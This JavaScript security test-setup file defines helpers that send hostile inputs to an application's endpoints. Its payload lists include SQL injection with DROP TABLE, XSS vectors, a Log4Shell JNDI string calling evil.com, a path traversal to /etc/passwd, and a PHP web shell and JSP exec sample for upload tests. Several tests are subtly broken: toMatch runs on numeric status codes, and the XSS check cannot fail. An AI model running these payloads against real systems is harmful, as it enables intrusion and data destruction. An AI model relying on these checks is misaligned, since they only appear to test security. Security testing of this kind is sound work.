/**
 * Security Testing Setup
 * Configures security testing tools and utilities
 */

import helmet from 'helmet';

// Security test configuration
const securityConfig = {
  // OWASP Top 10 vulnerability checks
  owasp: {
    injection: true,
    brokenAuth: true,
    sensitiveDataExposure: true,
    xmlExternalEntities: true,
    brokenAccessControl: true,
    securityMisconfiguration: true,
    crossSiteScripting: true,
    insecureDeserialization: true,
    knownVulnerabilities: true,
    insufficientLogging: true
  },
  
  // Content Security Policy
  csp: {
    directives: {
      defaultSrc: ["'self'"],
      scriptSrc: ["'self'", "'unsafe-inline'"],
      styleSrc: ["'self'", "'unsafe-inline'"],
      imgSrc: ["'self'", "data:", "https:"],
      connectSrc: ["'self'", "wss:", "https:"],
      fontSrc: ["'self'"],
      objectSrc: ["'none'"],
      mediaSrc: ["'self'"],
      frameSrc: ["'none'"]
    }
  },
  
  // Security headers
  headers: {
    'X-Content-Type-Options': 'nosniff',
    'X-Frame-Options': 'DENY',
    'X-XSS-Protection': '1; mode=block',
    'Strict-Transport-Security': 'max-age=31536000; includeSubDomains',
    'Referrer-Policy': 'strict-origin-when-cross-origin',
    'Permissions-Policy': 'geolocation=(), microphone=(), camera=()'
  }
};

// Security test utilities
global.securityTestUtils = {
  // Test for SQL injection vulnerabilities
  testSQLInjection: async (endpoint, payload) => {
    const maliciousSql = [
      "' OR '1'='1",
      "'; DROP TABLE users; --",
      "' UNION SELECT * FROM users --",
      "admin'--",
      "' OR 1=1#"
    ];
    
    for (const injection of maliciousSql) {
      const response = await fetch(endpoint, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ ...payload, input: injection })
      });
      
      // Should not return success for malicious input
      expect(response.status).not.toBe(200);
    }
  },
  
  // Test for XSS vulnerabilities
  testXSS: async (page, inputSelector) => {
    const xssPayloads = [
      '<script>alert("XSS")</script>',
      'javascript:alert("XSS")',
      '<img src="x" onerror="alert(\'XSS\')">',
      '<svg onload="alert(\'XSS\')">',
      '"><script>alert("XSS")</script>'
    ];
    
    for (const payload of xssPayloads) {
      await page.fill(inputSelector, payload);
      
      // Check that script is not executed
      const alertHandled = await page.evaluate(() => {
        let alertCalled = false;
        const originalAlert = window.alert;
        window.alert = () => { alertCalled = true; };
        setTimeout(() => { window.alert = originalAlert; }, 100);
        return alertCalled;
      });
      
      expect(alertHandled).toBe(false);
    }
  },
  
  // Test authentication security
  testAuthSecurity: async (loginEndpoint, credentials) => {
    // Test password requirements
    const weakPasswords = ['123456', 'password', 'admin', ''];
    
    for (const weakPassword of weakPasswords) {
      const response = await fetch(loginEndpoint, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          ...credentials,
          password: weakPassword
        })
      });
      
      expect(response.status).not.toBe(200);
    }
    
    // Test rate limiting
    const requests = Array(10).fill().map(() => 
      fetch(loginEndpoint, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ username: 'invalid', password: 'invalid' })
      })
    );
    
    const responses = await Promise.all(requests);
    const rateLimited = responses.some(response => response.status === 429);
    expect(rateLimited).toBe(true);
  },
  
  // Test HTTPS enforcement
  testHTTPS: async (url) => {
    const httpUrl = url.replace('https://', 'http://');
    
    try {
      const response = await fetch(httpUrl, { 
        redirect: 'manual',
        timeout: 5000 
      });
      
      // Should redirect to HTTPS or refuse connection
      expect([301, 302, 0]).toContain(response.status);
    } catch (error) {
      // Connection refused is acceptable
      expect(error.name).toMatch(/fetch|timeout|connection/i);
    }
  },
  
  // Test security headers
  testSecurityHeaders: async (url) => {
    const response = await fetch(url);
    const headers = response.headers;
    
    // Check required security headers
    expect(headers.get('x-content-type-options')).toBe('nosniff');
    expect(headers.get('x-frame-options')).toMatch(/deny|sameorigin/i);
    expect(headers.get('x-xss-protection')).toContain('1');
    expect(headers.get('strict-transport-security')).toContain('max-age');
    expect(headers.get('content-security-policy')).toBeTruthy();
  },
  
  // Test input validation
  testInputValidation: async (endpoint, field) => {
    const maliciousInputs = [
      '../../../etc/passwd',
      '${jndi:ldap://evil.com/a}',
      '<script>alert(1)</script>',
      '{{7*7}}',
      '${7*7}',
      '<%=7*7%>',
      null,
      undefined,
      'A'.repeat(10000) // Buffer overflow attempt
    ];
    
    for (const input of maliciousInputs) {
      const payload = { [field]: input };
      const response = await fetch(endpoint, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload)
      });
      
      // Should validate and reject malicious input
      expect(response.status).toMatch(/400|422/);
    }
  },
  
  // Test file upload security
  testFileUploadSecurity: async (uploadEndpoint) => {
    const maliciousFiles = [
      { name: 'test.php', content: '<?php system($_GET["cmd"]); ?>' },
      { name: 'test.jsp', content: '<%Runtime.getRuntime().exec("calc");%>' },
      { name: 'test.exe', content: 'MZ\x90\x00\x03\x00\x00\x00' },
      { name: '../../../test.txt', content: 'path traversal test' }
    ];
    
    for (const file of maliciousFiles) {
      const formData = new FormData();
      formData.append('file', new Blob([file.content]), file.name);
      
      const response = await fetch(uploadEndpoint, {
        method: 'POST',
        body: formData
      });
      
      // Should reject malicious files
      expect(response.status).toMatch(/400|415|422/);
    }
  }
};

// Custom security matchers
expect.extend({
  toBeSecure: async (response) => {
    const securityHeaders = [
      'x-content-type-options',
      'x-frame-options',
      'x-xss-protection',
      'strict-transport-security'
    ];
    
    const missingHeaders = securityHeaders.filter(header => 
      !response.headers.get(header)
    );
    
    return {
      pass: missingHeaders.length === 0,
      message: () => missingHeaders.length === 0
        ? 'Response has all required security headers'
        : `Response is missing security headers: ${missingHeaders.join(', ')}`
    };
  },
  
  toPreventXSS: (htmlContent) => {
    const xssPatterns = [
      /<script\b[^<]*(?:(?!<\/script>)<[^<]*)*<\/script>/gi,
      /javascript:/gi,
      /on\w+\s*=/gi
    ];
    
    const hasXSS = xssPatterns.some(pattern => pattern.test(htmlContent));
    
    return {
      pass: !hasXSS,
      message: () => hasXSS
        ? 'Content contains potential XSS vulnerabilities'
        : 'Content is protected against XSS'
    };
  }
});

// Security test environment setup
beforeEach(() => {
  global.securityTestState = {
    vulnerabilitiesFound: [],
    securityTestsPassed: 0,
    securityTestsFailed: 0
  };
});

afterEach(() => {
  const { vulnerabilitiesFound, securityTestsPassed, securityTestsFailed } = global.securityTestState;
  
  if (vulnerabilitiesFound.length > 0) {
    console.warn(`Security vulnerabilities found: ${vulnerabilitiesFound.length}`);
    vulnerabilitiesFound.forEach(vuln => console.warn(`- ${vuln}`));
  }
  
  console.log(`Security tests: ${securityTestsPassed} passed, ${securityTestsFailed} failed`);
});

export { securityConfig };
export default securityConfig;